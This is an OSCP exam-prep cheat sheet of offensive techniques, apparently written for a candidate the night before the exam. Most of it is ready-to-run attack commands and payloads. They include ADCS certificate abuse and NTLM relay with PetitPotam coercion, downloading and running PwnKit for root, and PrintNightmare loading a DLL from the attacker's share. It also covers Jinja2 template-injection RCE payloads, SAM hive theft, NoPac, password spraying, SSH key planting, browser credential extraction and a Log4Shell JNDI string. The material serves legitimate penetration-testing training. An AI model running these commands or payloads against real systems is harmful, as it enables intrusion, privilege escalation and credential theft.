# OSCP Supplementary Techniques — gaps not covered in your vault

Things I noticed are missing or thin in your notes that have been showing up in current OSCP exams (post-AD-set rework). Triaged by likelihood-of-appearance and learn-tonight cost. Don't try to master these — just learn the **recognition pattern** and one canned command.

---

## 🔴 HIGH PRIORITY — likely on the modern exam, learn the trigger + one command

### 1. ADCS attacks (Certipy) — **biggest gap**

OSCP added Active Directory Certificate Services to scope. Most common are ESC1 and ESC8.

**Recognition:**
- A CA is reachable: port 80/443 on a host with `/certsrv/` (ESC8) or `pki` in hostname.
- BloodHound or LDAP enum shows `Cert Publishers` or template names like `User`, `WebServer`, `Machine`.

**One-shot enum:**

```bash
certipy-ad find -u <USER>@<DOMAIN> -p '<PASS>' -dc-ip <DC_IP> -stdout -vulnerable
```

Look for `[!] Vulnerabilities: ESC1` or `ESC8`.

**ESC1 (template lets enrollee supply SAN, has Client Authentication EKU):**

```bash
# request a cert as Administrator using a vulnerable template
certipy-ad req -u <USER>@<DOMAIN> -p '<PASS>' -ca <CA_NAME> \
  -template <VULN_TEMPLATE> -upn administrator@<DOMAIN> -dc-ip <DC_IP>

# auth with the cert to get NTLM hash
certipy-ad auth -pfx administrator.pfx -dc-ip <DC_IP>
# → returns Administrator NT hash → PTH to DC
```

**ESC8 (Web Enrollment over HTTP, no PKINIT required, NTLM relay path):**

```bash
# coerce + relay to /certsrv/ — relay produces a cert for the relayed account
impacket-ntlmrelayx -t http://<CA_HOST>/certsrv/certfnsh.asp --adcs -smb2support
# trigger: PetitPotam / PrinterBug / DFSCoerce against any DC
python3 PetitPotam.py -u '' -p '' <KALI> <DC_IP>
# → cert returned → certipy-ad auth -pfx ...
```

### 2. Linux PwnKit (CVE-2021-4034) — easiest local-root in years

**Recognition:** Almost every unpatched Ubuntu 18.04/20.04, Debian 10/11, CentOS 7/8 box. `pkexec` exists in `/usr/bin/pkexec` with SUID set.

**Check:**

```bash
ls -la /usr/bin/pkexec   # should be -rwsr-xr-x
```

**Exploit (one binary, no compile needed):**

```bash
# from kali — github.com/ly4k/PwnKit
wget https://github.com/ly4k/PwnKit/raw/main/PwnKit -O pwnkit
chmod +x pwnkit
./pwnkit
# → root shell
```

If they patched pkexec but kernel is old, try:

### 3. Sudo Baron Samedit (CVE-2021-3156) — broad sudo LPE

**Recognition:** sudo version `< 1.9.5p2`.

```bash
sudoedit -s '\' $(python3 -c 'print("A"*1000)')   # segfault = vulnerable
```

**Exploit:** `github.com/blasty/CVE-2021-3156` or `github.com/worawit/CVE-2021-3156` (multi-distro).

### 4. Windows SeriousSAM / HiveNightmare (CVE-2021-36934)

**Recognition:** Windows 10 1809+ or Server 2019+, any user can read SAM/SYSTEM/SECURITY via shadow copies.

```cmd
icacls C:\Windows\System32\config\SAM
:: if "BUILTIN\Users:(I)(RX)" appears → vulnerable
```

**Exploit:**

```powershell
# from any low-priv user
vssadmin list shadows
# pick HarddiskVolumeShadowCopyN
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SAM C:\Users\Public\SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SYSTEM C:\Users\Public\SYSTEM
```

```bash
impacket-secretsdump -sam SAM -system SYSTEM LOCAL
```

### 5. PrintNightmare (CVE-2021-1675 / 34527)

**Recognition:** any Windows host with Print Spooler running and unpatched (mid-2021 or earlier patch level).

```bash
# remote LPE / RCE
python3 CVE-2021-1675.py <DOMAIN>/<USER>:'<PASS>'@<TARGET> '\\<KALI>\share\addCube.dll'
```

Drop a malicious DLL via SMB share (`impacket-smbserver share .`); spooler loads it as SYSTEM.

### 6. GPP cPassword (still appears on older domains)

**Recognition:** any SYSVOL share with `Groups.xml`, `Services.xml`, `Drives.xml`, `ScheduledTasks.xml`.

```bash
smbclient //<DC_IP>/SYSVOL -U '<USER>%<PASS>'
# recurse on; mget **/Groups.xml
```

**Decrypt the cpassword (Microsoft published the AES key):**

```bash
gpp-decrypt 'edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ'
# → plaintext password
```

### 7. SSTI — the modern web RCE you might face

**Recognition:** any input that gets reflected (404 page name, search field, error message). Test with `{{7*7}}` and `${7*7}`.

```text
{{7*7}}              → 49 = Jinja2/Twig
${7*7}               → 49 = FreeMarker / Smarty
*{7*7}               → 49 = Thymeleaf
<%= 7*7 %>           → 49 = ERB (Ruby)
```

**Jinja2 RCE (your most likely target — Flask/Python apps):**

```python
{{ self._TemplateReference__context.cycler.__init__.__globals__.os.popen('id').read() }}
{{ ''.__class__.__mro__[1].__subclasses__()[<index>]('id', shell=True, stdout=-1).communicate() }}
# easier:
{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}
```

Use **tplmap** if you suspect SSTI but can't manually trigger:

```bash
python3 tplmap.py -u 'http://<IP>/page?name=*'
```

### 8. WebDAV upload (overlooked easy win)

**Recognition:** `OPTIONS *` shows `PUT, DELETE, MOVE, COPY` allowed; banner mentions WebDAV.

```bash
davtest -url http://<IP>
cadaver http://<IP>
> put shell.aspx
> put cmd.asp
```

If extension is filtered: upload as `.txt` then MOVE to `.aspx`:

```text
> put shell.txt
> move shell.txt shell.aspx
```

### 9. Restricted shell breakout (rbash)

**Recognition:** SSH drops you in `rbash`, you can't `cd`, `/`, redirect, etc.

**Breakouts (try in this order):**

```bash
# during ssh
ssh user@host -t "bash --noprofile"
ssh user@host -t "/bin/sh"

# inside rbash
BASH_CMDS[a]=/bin/sh; a
export PATH=$PATH:/bin
export PATH=$PATH:/usr/bin
vi → :set shell=/bin/bash → :shell
```

### 10. WPScan / framework-specific scanners

```bash
# WordPress (very common standalone)
wpscan --url http://<IP> --enumerate u,vp,vt --api-token <free-token>

# Joomla
joomscan -u http://<IP>

# Drupal
droopescan scan drupal -u http://<IP>
```

---

## 🟡 MEDIUM PRIORITY — possible on exam, easy to recognize

### 11. Targeted Kerberoasting via WriteSPN / GenericWrite

If BloodHound shows you have `GenericWrite` on a user with no SPN, set one and Kerberoast it:

```bash
impacket-targetedKerberoast -d <DOMAIN> -u <USER> -p '<PASS>' --request-user <TARGET>
# OR manually:
addspn.py -u <DOMAIN>\\<USER> -p '<PASS>' -t <TARGET> -s 'HTTP/anything'
impacket-GetUserSPNs -request-user <TARGET> -dc-ip <DC_IP> <DOMAIN>/<USER>:'<PASS>'
```

### 12. Shadow Credentials (msDS-KeyCredentialLink)

If you have `GenericAll`/`GenericWrite` on a user or computer, write a key credential and PKINIT:

```bash
certipy-ad shadow auto -u <USER>@<DOMAIN> -p '<PASS>' -account <TARGET> -dc-ip <DC_IP>
# returns NT hash for <TARGET>
```

### 13. LAPS password read

If your user has `ExtendedRight` (`All-Extended-Rights` or `ms-Mcs-AdmPwd`) on a computer:

```bash
nxc ldap <DC_IP> -u <USER> -p '<PASS>' -M laps
# OR
crackmapexec ldap <DC_IP> -u <USER> -p '<PASS>' --module laps
# OR
ldapsearch -x -H ldap://<DC_IP> -D '<DOMAIN>\<USER>' -w '<PASS>' \
  -b "DC=<...>,DC=<...>" "(ms-MCS-AdmPwd=*)" ms-MCS-AdmPwd
```

### 14. Constrained Delegation (S4U2Self/S4U2Proxy)

If a user has `msDS-AllowedToDelegateTo` set:

```bash
impacket-getST -spn cifs/<TARGET> -impersonate Administrator -dc-ip <DC_IP> <DOMAIN>/<USER>:'<PASS>'
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass <TARGET>
```

### 15. NoPac (CVE-2021-42278 + 42287, sAMAccountName spoofing)

Any unpatched DC with default `MachineAccountQuota=10`:

```bash
python3 noPac.py <DOMAIN>/<USER>:'<PASS>' -dc-ip <DC_IP> --impersonate administrator -shell
# instant DA shell
```

### 16. Coerced auth (PetitPotam / PrinterBug / DFSCoerce)

Used WITH ntlmrelayx for ESC8 (above) or to dump hash via Responder.

```bash
# coerce
python3 PetitPotam.py -u '<USER>' -p '<PASS>' <KALI> <DC_IP>
python3 dfscoerce.py -u '<USER>' -p '<PASS>' <KALI> <DC_IP>
python3 printerbug.py <DOMAIN>/<USER>:'<PASS>'@<DC_IP> <KALI>
```

### 17. JWT attacks

```bash
# none-algorithm
echo -n '{"alg":"none","typ":"JWT"}' | base64 | tr -d '='
# → header.payload.   (empty signature)

# weak secret
hashcat -m 16500 token.jwt /usr/share/wordlists/rockyou.txt

# kid path traversal / jku/x5u confusion → use jwt_tool
python3 jwt_tool.py <token> -X a    # try "none"
python3 jwt_tool.py <token> -C -d secrets.txt
```

### 18. Username-as-password spray (always try, free win)

```bash
nxc smb <DC_IP> -u users.txt -p users.txt --no-bruteforce --continue-on-success
# add 'password', 'Password1', 'Welcome1', '<Company>2024!', '<Season>2024!'
```

### 19. SSH key drop when authorized_keys is writable

```bash
# generate on kali
ssh-keygen -t rsa -f mykey -N ''
# append to victim
echo "$(cat mykey.pub)" >> /home/<user>/.ssh/authorized_keys
ssh -i mykey <user>@<IP>
```

### 20. Browser stored creds (if you get GUI / RDP)

```cmd
:: Chrome / Edge
type "%LocalAppData%\Google\Chrome\User Data\Default\Login Data"  :: SQLite + DPAPI encrypted
:: use SharpChrome, LaZagne, or mimikatz to decrypt
LaZagne.exe browsers
```

---

## 🟢 LOW PRIORITY — be aware they exist

- **Spring4Shell (CVE-2022-22965)**: Spring + Tomcat + JDK ≥ 9, look for war upload via crafted POST.
- **Log4Shell (CVE-2021-44228)**: only on very old / specific labs. `${jndi:ldap://kali/a}` in any header.
- **OverlayFS (CVE-2023-0386)**: kernel < 6.2 with overlayfs + idmap mounts (rare in OSCP imagery).
- **DnsAdmins → DLL load on DC** (`dnscmd /config /serverlevelplugindll \\kali\share\evil.dll`): only if user is in DnsAdmins.
- **Unconstrained delegation + Spooler**: needs printerbug + monitoring captured TGTs (Rubeus monitor). Complex; skip.
- **DCOM lateral movement (MMC20.Application)**: alternative to wmiexec when blocked.
- **PrintNightmare's drive-by variant** via `PrintConfig.dll`.
- **SCCM / SYSTEM Center** abuse (NetExec module exists; rare).
- **Vault / SecretServer browser cookies** stored by KeePass-like tools.
- **PHP type juggling** (`0e...` strings comparing as `==` to numbers): worth knowing for one-line CTF wins.
- **NoSQL injection** (`{"$ne":1}`, `{"$regex":".*"}`): MongoDB-backed login bypass.
- **GraphQL introspection**: `query { __schema { types { name } } }` reveals all queries.
- **XXE with PHP filter**: read source via `php://filter/convert.base64-encode/resource=...`.
- **Race conditions / TOCTOU**: rare; if cron runs every 1 min, good for cred stealing scripts.

---

## Tools to verify you have installed (apt or git clone) before tomorrow

```bash
which certipy-ad bloodyAD coercer impacket-ntlmrelayx evil-winrm nxc
# certipy: pip install certipy-ad
# bloodyAD: pip install bloodyAD
# coercer: pip install coercer
# pwnKit: wget the binary into ~/oscp-tools/

# also useful:
which jwt_tool tplmap wpscan davtest cadaver gpp-decrypt
which mimikatz.exe SigmaPotato.exe GodPotato.exe PrintSpoofer64.exe agent.exe
```

If any are missing, install tonight. Don't install at 3am during the exam.

---

## Things to recognize but NOT spend time on tomorrow

- Don't write your own BOF — your vault has none and modern OSCP doesn't require it.
- Don't manually craft golden tickets — `secretsdump -just-dc` + PTH is enough.
- Don't try to bypass strong AV — the exam doesn't gate on AV.
- Don't reverse-engineer custom binaries longer than 30 min — strings/ltrace/Ghidra-quick pass only.
- Don't use Metasploit on more than ONE box — exam rules limit it.

---

## The "I've never seen this" reflex

If you hit something genuinely unfamiliar tomorrow:

1. **Banner-grab** with `nc -nv` and Google `<product> <version> exploit`.
2. **`searchsploit <product>`** — local DB, no internet needed.
3. **Check this file** — odds are the technique is in the lists above.
4. If still nothing in 10 min → **rotate machine**. Time is your scarcest resource.

---

## Final note

You don't need to learn any of these tonight. Skim this once. Tomorrow, when you see `pkexec` SUID, or `/certsrv/` in a URL, or a 404 page reflecting your input, or `Groups.xml` in a SYSVOL listing — the recognition will fire and you'll know which command to run.

Trust the patterns you already drilled. This is just the safety net.
